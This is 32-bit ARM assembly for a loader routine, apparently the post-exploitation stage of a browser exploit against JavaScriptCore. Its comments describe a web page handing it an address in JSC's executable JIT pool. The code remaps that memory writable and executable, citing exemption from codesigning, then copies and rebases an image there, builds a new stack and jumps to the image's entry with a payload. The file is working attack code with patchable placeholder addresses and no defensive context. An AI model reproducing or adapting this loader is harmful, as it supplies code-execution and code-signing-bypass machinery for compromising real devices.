 .syntax unified
 .arm
 .text

 @ Position-independent string literal next to its use.  The blob is raw
 @ .text copied into the JIT page, so long-range adr/literal-address relocs
 @ are not available; keep every string within adr range.
 .macro ADRSTR reg, str
    adr     \reg, Ls\@
    b       1f
Ls\@:       .asciz "\str"
    .align 2
1:
 .endm

 .globl _tessera_loader
_tessera_loader:
    @ Only one MAP_JIT entry may exist per address space and JSC owns it,
    @ so a second MAP_JIT mmap fails.  The page instead passes an address
    @ at the end of JSC's 16 MB executable pool; make that writable,
    @ copy/rebase there, then set RX/RW exactly as before.
    @ L_dest is the base of JSC's executable pool.  How much of it is
    @ actually mapped varies per process, so try the largest in-pool spot
    @ first and walk down until mprotect accepts the whole image.
    @ 1) Ask for a private MAP_JIT region first: executable memory obtained
    @    this way is exempt from the codesigning check by construction.
    mov     r0, #0
    ldr     r1, L_len
    add     r1, r1, #0x1000
    mov     r2, #7
    ldr     r3, L_jitflags
    mvn     r5, #0
    mov     r6, #0
    push    {r5, r6}
    ldr     r4, L_mmap
    blx     r4
    add     sp, sp, #8
    mov     r7, r0
    cmp     r7, #0
    bge     21f

    @ 2) fall back to offsets inside JSC's pool
    ldr     r6, L_dest
    cmp     r6, #0
    beq     20f
    adr     r5, L_offs
    ldr     r10, L_noff
10: ldr     r4, [r5], #4
    add     r7, r6, r4
    ldr     r1, L_len
    add     r1, r1, r7
    ldr     r2, =0x80000000
    cmp     r1, r2
    bcs     11f                 @ would cross into kernel space
    mov     r0, r7
    ldr     r1, L_len
    mov     r2, #7
    ldr     r4, L_mprot
    blx     r4
    cmp     r0, #0
    bge     21f
11: subs    r10, r10, #1
    bne     10b
    b       20f
20: b       8f
21:

    @ copy the image
    ldr     r8, L_src
    ldr     r9, L_len
    mov     r10, r7
1:  ldrb    r11, [r8], #1
    strb    r11, [r10], #1
    subs    r9, r9, #1
    bne     1b

    @ rebases: table lives outside the copied image (page supplies its
    @ address; the old hard-coded src+0x10000 aliased __DATA and corrupted
    @ every CFString in the first 0x254 bytes).
    ldr     r8, L_tab
    ldr     r9, L_nreb
2:  ldr     r10, [r8], #4
    ldr     r11, [r7, r10]
    add     r11, r11, r7
    str     r11, [r7, r10]
    subs    r9, r9, #1
    bne     2b

    @ __TEXT RX, __DATA RW (sizes come from the real segments)
    ldr     r4, L_mprot
    mov     r0, r7
    ldr     r1, L_textend
    mov     r2, #5
    blx     r4
    mov     r8, r0
    ldr     r4, L_mprot
    ldr     r0, L_textend
    add     r0, r0, r7
    ldr     r1, L_datasize
    mov     r2, #3
    blx     r4
    add     r8, r8, r0

    @ syslog(3, "T%x %x", base, mprotect_rc)
    mov     r0, #3
    ADRSTR  r1, "T%x %x"
    mov     r2, r7
    mov     r3, r8
    ldr     r4, L_syslog
    blx     r4

    @ sys_cache_control(2, base, len)
    ldr     r4, L_sysc
    mov     r0, #2
    mov     r1, r7
    ldr     r2, L_len
    blx     r4

    @ fresh stack, required: 1 MB, then 256 KB, then 64 KB.
    mov     r0, #0
    ldr     r1, L_sz1m
    mov     r2, #3
    ldr     r3, L_flags
    mvn     r5, #0
    mov     r6, #0
    mov     r10, #0
    mov     r12, #0
    push    {r5, r6, r10, r12}
    ldr     r4, L_mmap
    blx     r4
    add     sp, sp, #16
    mov     r8, r0
    cmp     r8, #0
    bge     3f

    mov     r0, #3
    ADRSTR  r1, "S%x %x"
    ldr     r2, L_sz1m
    mov     r3, r8
    ldr     r4, L_syslog
    blx     r4

    mov     r0, #0
    ldr     r1, L_sz256k
    mov     r2, #3
    ldr     r3, L_flags
    mvn     r5, #0
    mov     r6, #0
    mov     r10, #0
    mov     r12, #0
    push    {r5, r6, r10, r12}
    ldr     r4, L_mmap
    blx     r4
    add     sp, sp, #16
    mov     r8, r0
    cmp     r8, #0
    bge     4f

    mov     r0, #3
    ADRSTR  r1, "S%x %x"
    ldr     r2, L_sz256k
    mov     r3, r8
    ldr     r4, L_syslog
    blx     r4

    mov     r0, #0
    ldr     r1, L_sz64k
    mov     r2, #3
    ldr     r3, L_flags
    mvn     r5, #0
    mov     r6, #0
    mov     r10, #0
    mov     r12, #0
    push    {r5, r6, r10, r12}
    ldr     r4, L_mmap
    blx     r4
    add     sp, sp, #16
    mov     r8, r0
    cmp     r8, #0
    bge     5f

    mov     r0, #3
    ADRSTR  r1, "S%x %x"
    ldr     r2, L_sz64k
    mov     r3, r8
    ldr     r4, L_syslog
    blx     r4

    @ every mmap failed: malloc a heap-backed stack instead
    ldr     r0, L_hsz
    ldr     r4, L_malloc
    blx     r4
    mov     r8, r0
    cmp     r8, #0
    beq     9f
    mov     r0, #3
    ADRSTR  r1, "M%x %x"
    mov     r2, r8
    ldr     r3, L_hsz
    ldr     r4, L_syslog
    blx     r4
    ldr     r9, L_hsz
    b       6f
9:  mov     r0, #3
    ADRSTR  r1, "X"
    ldr     r4, L_syslog
    blx     r4
    b       7f

3:  ldr     r9, L_sz1m
    b       6f
4:  ldr     r9, L_sz256k
    b       6f
5:  ldr     r9, L_sz64k

    @ r8 = stack base, r9 = stack size.  Switch before logging: syslog
    @ does not preserve r9 on this platform, and a wrong sp must never be
    @ handed to the entry (it faults on the first push).
6:  mov     sp, r8
    add     sp, sp, r9
    mov     r11, #0
    mov     r0, #3
    ADRSTR  r1, "T%x %x"
    mov     r2, r7
    mov     r3, r8
    ldr     r4, L_syslog
    blx     r4
    ldr     r4, L_entry
    add     r4, r4, r7
    ldr     r0, L_payload
    ldr     r1, L_plen
    blx     r4

7:  b       7b

8:  ldr     r4, L_err
    blx     r4
    ldr     r3, [r0]
    mov     r0, #3
    ADRSTR  r1, "F%x %x"
    mov     r2, r7
    ldr     r4, L_syslog
    blx     r4
    b       7b

    .align 2
L_mmap:     .word 0x11111101
L_mprot:    .word 0x11111102
L_sysc:     .word 0x11111103
L_syslog:   .word 0x11111104
L_src:      .word 0x11111105
L_len:      .word 0x11111106
L_flags:    .word 0x11111107
L_entry:    .word 0x11111108
L_payload:  .word 0x11111109
L_plen:     .word 0x1111110a
L_nreb:     .word 0x1111110b
L_err:      .word 0x1111110c
L_sz1m:     .word 0x00100000
L_tab:      .word 0x1111110e
L_malloc:   .word 0x1111110f
L_textend:  .word 0x11111110
L_datasize: .word 0x11111111
L_imgflags: .word 0x11111112
L_dest:     .word 0x11111113
L_sz256k:   .word 0x00040000
L_sz64k:    .word 0x00010000
L_hsz:      .word 0x00020000
L_offs:     .word 0x00FC0000
            .word 0x00800000
            .word 0x00400000
            .word 0x00200000
            .word 0x00100000
            .word 0x00080000
L_noff:     .word 6
L_jitflags: .word 0x00001802
